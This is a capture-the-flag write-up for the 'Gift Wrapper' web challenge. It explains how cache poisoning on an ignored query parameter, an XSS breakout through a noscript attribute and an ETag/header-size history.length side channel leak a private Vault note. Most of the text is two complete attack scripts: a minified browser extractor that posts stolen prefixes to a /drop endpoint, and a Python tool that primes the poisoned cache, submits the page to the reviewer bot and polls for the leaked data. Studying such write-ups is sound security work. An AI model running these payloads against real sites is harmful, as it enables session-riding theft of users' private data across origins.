# Writeup — Gift Wrapper (Web, 484 pts)

> **Source:** [krauq — BackdoorCTF 2026](https://ctf.krauq.com/backdoorctf-2026) (community writeup).
> Text and code are the author's; only paths and local-run notes were adapted to this archive.

- **Challenge:** Web / Gift Wrapper — 484 pts, 91 solves · [`../description.md`](../description.md)
- **Handout:** [`../files/`](../files) (1 file)
- **Local instance:** `http://127.0.0.1:6012` (app) / `:6013` (vault) — original endpoint is offline; see [`../recreate/`](../recreate)
- **Run it:** `cd "Web/Gift Wrapper/recreate/local" && ./run.sh` (no Docker; or `cd ../server && docker compose up --build` on a machine with ≥8 vCPU and enough Docker disk)
- **Note:** the scripts below still point at the original host (`136.71.x.x`); swap in `127.0.0.1` + the local port above to run them against the recreation.

---

## Description

A reviewer opens a user-supplied Studio workspace. The private Vault lives on another origin, and the Studio cache ignores the `html` query parameter in its key.

## Solution

Priming `/studio?team=TOKEN&html=PAYLOAD` made the bot’s later `/studio?team=TOKEN` visit receive the cached page. The HTML escaped through a `noscript` attribute. The first payload failed because both the outer attribute and inner `atob('...')` used single quotes, truncating the handler to `eval(atob(`. Backticks inside the handler preserved the complete payload.

The Vault's search only answered membership, not content. A cross-origin ETag and header-size difference made that membership bit visible through a popup's history length. With a query padded to the boundary, a miss took one history path and a hit another. The final extractor used serial probes for calibration and four-way batches for characters, with longer waits when the bot was busy. The new instance's reviewer visited the corrected page, wrote prefix checkpoints to `/drop`, and finished the flag in one visit.

The code below builds, primes, reports and monitors the payload. The JavaScript is the exact browser extractor used in the final run. Workspace tokens are generated at runtime and are not included here.

**Process**

1. Compare the Studio prime and reviewer URLs. The cache key includes host, path, team token and RSC state but omits `html`, so a response primed with `html=PAYLOAD` is served to a later request without that parameter.
2. The renderer serializes a sanitized attribute inside `noscript`. A quoted value containing `"></noscript><img src=x onerror=...>` breaks out and creates an executable image handler. The original base64 wrapper used `atob('...')` inside a single-quoted attribute, truncating the handler to `eval(atob(`; replacing those inner quotes with backticks preserves the complete handler.
3. The bot first writes the flag as a Vault note, then opens Studio in the same browser context. The Vault cookie survives, but Studio cannot read Vault HTML directly across origins. The Vault search renders a matching note as one extra `<li>`.
4. Pad the Vault page with three controlled notes so a known miss renders at 4,095 bytes. A matching flag note crosses 4,096 bytes, changing Express's ETag length. Pad the query URL near the request-header limit. On a repeated credentialed popup navigation, the small response returns 304 while the larger ETag makes the header exceed the limit and returns 431. After returning the popup to `about:blank`, Studio can distinguish those outcomes by `history.length` without reading Vault content.
5. Calibrate the boundary with known miss and hit queries, then test candidate characters in four-way batches. Save prefix checkpoints through the token's `/drop` endpoint so one reviewer visit can resume. The corrected report on the additional instance completed the flag.

Reads the review page, extracts the vault note in bounded slices, and resumes from saved progress.

```javascript
(async()=>{let V='http://vault:3000',T='__TOKEN__',P='__PREFIX__',A='_eintraods34hpclw7byu015kfg8926jmzvqx}ABCDEFGHIJKLMNOPQRSTUVWXYZ-./!,',t=Date.now(),seq=0,L=0;const nap=n=>new Promise(r=>setTimeout(r,n)),send=(s,x={})=>fetch('/drop?t='+T,{method:'POST',body:JSON.stringify({stage:s,prefix:P,...x})});async function add(n){let f=document.createElement('form'),i=document.createElement('input');f.method='POST';f.action=V+'/new';f.target='giftpad';i.name='note';i.value=n;f.append(i);document.body.append(f);f.submit();f.remove();await nap(40)}function url(q,len){let pre=V+'/?query='+encodeURIComponent(q)+'&n='+String(seq++).padStart(4,'0')+'&z=';return pre+'A'.repeat(len-pre.length)}async function probe(q,len,d=200){let u=url(q,len),w=window.open('about:blank');if(!w)return -2;w.location=u;await nap(d);w.location=u;await nap(d);w.location='about:blank';await nap(d);let h;try{h=w.history.length}catch(e){h=-1}w.close();return h}async function batch(qs,len,delay=250){let ws=[];for(let q of qs){ws.push([window.open('about:blank'),url(q,len)]);await nap(10)}for(let [w,u] of ws)if(w)w.location=u;await nap(delay);for(let [w,u] of ws)if(w)w.location=u;await nap(delay);for(let [w] of ws)if(w)w.location='about:blank';await nap(delay);return ws.map(([w])=>{if(!w)return -2;let h;try{h=w.history.length}catch(e){h=-1}w.close();return h})}try{try{let x=await(await fetch('/drop?t='+T)).json();if(x?.prefix?.startsWith(P)&&x.prefix.length>P.length&&x.prefix.length<256&&!x.prefix.endsWith('}')&&!/[^ -~]/.test(x.prefix))P=x.prefix}catch{}while(Date.now()-t<104000){let tail=P.slice(-8),qs=[...A].map(c=>tail+c),mark='~'+P.length.toString(36)+'~',bad=mark+'~'.repeat(tail.length),head=qs.join(' ')+' '+bad+' '+mark+' ';let pad=window.open('about:blank','giftpad');for(let n of [760,760,764])await add(head.padEnd(n,'P'));await add(mark);if(!L){let lo=15000,hi=16200,a=await probe(bad,lo,200),b=await probe(bad,hi,200);if(a!==3||b!==2){await send('bounds',{a,b});return}for(let i=0;i<11&&hi-lo>1;i++){let m=(lo+hi)>>1;if(await probe(bad,m,200)===3)lo=m;else hi=m}L=lo}let miss=await probe(bad,L),control=await probe(mark,L);if(miss!==3||control!==2){await send('control',{miss,control,L});return}pad.close();let found='';for(let i=0;i<A.length;i+=4){if(Date.now()-t>102000){await send('time',{L});return}let cs=A.slice(i,i+4),h=await batch(cs.split('').map(c=>tail+c),L);if(h.some(x=>x!==2&&x!==3))h=await batch(cs.split('').map(c=>tail+c),L,400);if(h.some(x=>x!==2&&x!==3)){await send('probe-error',{h,i});return}let hits=h.map((x,j)=>x===2?cs[j]:'').filter(Boolean);if(hits.length>1){await send('ambiguous',{i});return}if(hits.length===1){found=hits[0];break}}if(!found){await send('no-hit',{L});return}if(await probe(tail+found,L)!==2){await send('confirm-failed',{L});return}P+=found;await send('prefix',{L});if(found==='}')return}await send('time',{L})}catch(e){await send('error',{error:String(e).slice(0,100)})}})();
```

Primes the corrected cached page, submits one review URL, and polls for the resulting vault data.

```python
"""Prime one fresh Gift token with the verified handler, queue one visit, and monitor it.

Run only by the live-endpoint owner. No platform flag value is printed.
"""

import base64
import json
import os
from pathlib import Path
import re
import time
from urllib.parse import urlencode

import requests


ROOT = Path(__file__).resolve().parent
BASE = "http://136.71.32.116:6012"
BOT_HOST = {"Host": "cache:8080"}
SOURCE = ROOT / "analysis/chrome152_replay_clean/freshsol_gift_resume_d200_b4.js"
TOKEN_FILE = ROOT / "operator_gift_extract8_token.secret"
DROP_FILE = ROOT / "operator_gift_extract8_latest.secret.json"
STATE_FILE = ROOT / "operator_gift_extract8_state.secret.json"
TIMEOUT = 15


def save_private(path: Path, data: bytes) -> None:
    tmp = path.with_name(path.name + ".tmp")
    fd = os.open(tmp, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
    with os.fdopen(fd, "wb") as out:
        out.write(data)
    os.replace(tmp, path)


def state_read() -> dict:
    try:
        value = json.loads(STATE_FILE.read_text())
    except FileNotFoundError:
        return {}
    if not isinstance(value, dict):
        raise RuntimeError("invalid run state")
    return value


def state_save(state: dict) -> None:
    save_private(STATE_FILE, json.dumps(state, separators=(",", ":")).encode())


def get_token(session: requests.Session) -> str:
    if TOKEN_FILE.exists():
        token = TOKEN_FILE.read_text()
    else:
        r = session.get(BASE + "/studio", timeout=TIMEOUT)
        r.raise_for_status()
        match = re.search(r'readOnly="" spellCheck="false" value="([A-Za-z0-9_-]{32})"', r.text)
        if not match:
            raise RuntimeError("workspace token missing")
        token = match.group(1)
        fd = os.open(TOKEN_FILE, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)
        with os.fdopen(fd, "w") as out:
            out.write(token)
    if not re.fullmatch(r"[A-Za-z0-9_-]{32}", token):
        raise RuntimeError("invalid saved token")
    return token


def known_prefix() -> str:
    # The browser payload reads the latest checkpoint from /drop at startup.
    # Keep its source stable while a cached page is awaiting reviewer visits.
    return "flag{"


def handler_ok(body: str, encoded: str) -> bool:
    handlers = re.findall(r'</noscript><img src=x onerror="(.*?)">', body, re.S)
    return handlers == ["eval(atob(`" + encoded + "`))"]


def prime(session: requests.Session, token: str) -> tuple[bool, str]:
    source = SOURCE.read_text()
    if source.count("__TOKEN__") != 1 or source.count("__PREFIX__") != 1:
        raise RuntimeError("unexpected source markers")
    prefix = known_prefix().replace("\\", "\\\\").replace("'", "\\'")
    js = source.replace("__TOKEN__", token).replace("__PREFIX__", prefix)
    encoded = base64.b64encode(js.encode()).decode()
    payload = '<img title=\'\"></noscript><img src=x onerror="eval(atob(`' + encoded + '`))">\'>'
    if len(payload) > 4096:
        raise RuntimeError("Studio payload exceeds 4096 characters")
    prime_url = BASE + "/studio?" + urlencode({"team": token, "html": payload})
    bot_url = BASE + "/studio?" + urlencode({"team": token})
    r = session.get(prime_url, headers=BOT_HOST, timeout=TIMEOUT)
    status = r.headers.get("X-Cache-Status", "unknown")
    if r.status_code != 200 or not handler_ok(r.text, encoded):
        print("prime_handler_invalid", "cache", status, "http", r.status_code, flush=True)
        return False, status
    r = session.get(bot_url, headers=BOT_HOST, timeout=TIMEOUT)
    hit_ok = (r.status_code == 200 and r.headers.get("X-Cache-Status") == "HIT"
              and handler_ok(r.text, encoded))
    print("prime", status, "payload_bytes", len(payload), "hit_exact_handler", hit_ok, flush=True)
    return hit_ok, status


def renew_if_due(session: requests.Session, token: str, state: dict) -> bool:
    if time.time() < state.get("next_prime_at", 0):
        return True
    try:
        good, status = prime(session, token)
        state["next_prime_at"] = time.time() + (3300 if good and status in ("MISS", "EXPIRED", "STALE") else 20)
    except requests.RequestException as exc:
        print("cache_renew_error", type(exc).__name__, flush=True)
        good = False
        state["next_prime_at"] = time.time() + 20
    state_save(state)
    return good


def queue_once(session: requests.Session, token: str, state: dict) -> None:
    if state.get("report_queued"):
        print("report_already_queued", flush=True)
        return
    url = "http://cache:8080/studio?team=" + token
    while True:
        if not renew_if_due(session, token, state):
            time.sleep(20)
            continue
        state["report_attempting"] = True
        state_save(state)
        try:
            r = session.post(BASE + "/api/report", json={"url": url}, timeout=TIMEOUT)
            data = r.json()
        except (requests.RequestException, ValueError) as exc:
            # A lost POST response is ambiguous: retrying could queue a second visit.
            state.update(report_attempting=False, report_unknown=True)
            state_save(state)
            raise RuntimeError("report outcome unknown; inspect before retrying") from exc
        if r.status_code == 202 and data.get("ok"):
            state.update(report_attempting=False, report_queued=True, report_unknown=False,
                         report_time=int(time.time()), ahead=data.get("ahead"),
                         eta_seconds=data.get("etaSeconds"))
            state_save(state)
            print("report_queued", "ahead", data.get("ahead"),
                  "eta_seconds", data.get("etaSeconds"), flush=True)
            return
        reason = str(data.get("error", "unknown"))
        if r.status_code == 429 and ("queue is full" in reason
                                     or "global report rate limit" in reason):
            state["report_attempting"] = False
            state_save(state)
            print("queue_full_retry", reason[:100], flush=True)
            time.sleep(5)
            continue
        state["report_attempting"] = False
        state_save(state)
        raise RuntimeError(f"report rejected HTTP {r.status_code}: {reason[:100]}")


def queue_resume(session: requests.Session, token: str, state: dict) -> None:
    """Request the next visit after an incomplete checkpoint, once the old visit ends."""
    if not state.get("resume_pending"):
        return
    if not renew_if_due(session, token, state):
        return
    state["report_attempting"] = True
    state_save(state)
    try:
        r = session.post(BASE + "/api/report",
                         json={"url": "http://cache:8080/studio?team=" + token},
                         timeout=TIMEOUT)
        data = r.json()
    except (requests.RequestException, ValueError) as exc:
        state.update(report_attempting=False, report_unknown=True)
        state_save(state)
        raise RuntimeError("resume report outcome unknown; operator review required") from exc
    state["report_attempting"] = False
    if r.status_code == 202 and data.get("ok"):
        state.update(resume_pending=False, report_time=int(time.time()),
                     ahead=data.get("ahead"), eta_seconds=data.get("etaSeconds"),
                     report_round=state.get("report_round", 1) + 1)
        state_save(state)
        print("resume_report_queued", "round", state["report_round"],
              "ahead", data.get("ahead"), "eta_seconds", data.get("etaSeconds"), flush=True)
        return
    state_save(state)
    if r.status_code == 429:
        # admit() rejects the same URL while pending or active, before charging budget.
        print("resume_report_waiting", str(data.get("error", "unknown"))[:80], flush=True)
        return
    raise RuntimeError(f"resume report rejected HTTP {r.status_code}: "
                       f"{str(data.get('error', 'unknown'))[:100]}")


def main() -> None:
    os.umask(0o077)
    session = requests.Session()
    state = state_read()
    if state.get("report_unknown") or state.get("report_attempting"):
        raise RuntimeError("previous report outcome unknown; operator review required")
    token = get_token(session)
    while True:
        try:
            good, status = prime(session, token)
        except requests.RequestException as exc:
            print("prime_transport_retry", type(exc).__name__, flush=True)
            good, status = False, "error"
        if good:
            state["next_prime_at"] = time.time() + (3300 if status in ("MISS", "EXPIRED", "STALE") else 20)
            state_save(state)
            break
        time.sleep(20)
    queue_once(session, token, state)
    last = DROP_FILE.read_bytes() if DROP_FILE.exists() else b""
    if last:
        obj = json.loads(last)
        if (isinstance(obj, dict) and obj.get("stage") == "prefix"
                and str(obj.get("prefix", "")).endswith("}")):
            return
    polls = 0
    while True:
        state = state_read()
        renew_if_due(session, token, state)
        try:
            r = session.get(BASE + "/drop?t=" + token, timeout=TIMEOUT)
            if r.status_code == 200 and r.content and r.content != last:
                last = r.content
                obj = json.loads(last)
                prefix = obj.get("prefix") if isinstance(obj, dict) else None
                if not isinstance(prefix, str) or not prefix.startswith("flag{") or len(prefix) > 255:
                    print("drop_invalid_prefix", flush=True)
                else:
                    save_private(DROP_FILE, last)
                    stage = str(obj.get("stage", "unknown"))[:32]
                    complete = stage == "prefix" and prefix.endswith("}")
                    print("drop_update", "stage", stage, "prefix_length", len(prefix),
                          "complete_shape", complete, flush=True)
                    if complete:
                        state["resume_pending"] = False
                        state_save(state)
                        return
                    if stage in ("prefix", "time", "bounds", "control", "probe-error", "confirm-failed", "ambiguous", "no-hit", "error"):
                        state["resume_pending"] = True
                        state_save(state)
        except (requests.RequestException, ValueError) as exc:
            print("drop_poll_error", type(exc).__name__, flush=True)
        polls += 1
        if polls % 6 == 0:
            print("drop_poll_heartbeat", polls, flush=True)
        if state.get("resume_pending"):
            queue_resume(session, token, state)
        time.sleep(10)


if __name__ == "__main__":
    main()
```

**Flag:** `flag{lbszskyritk}`
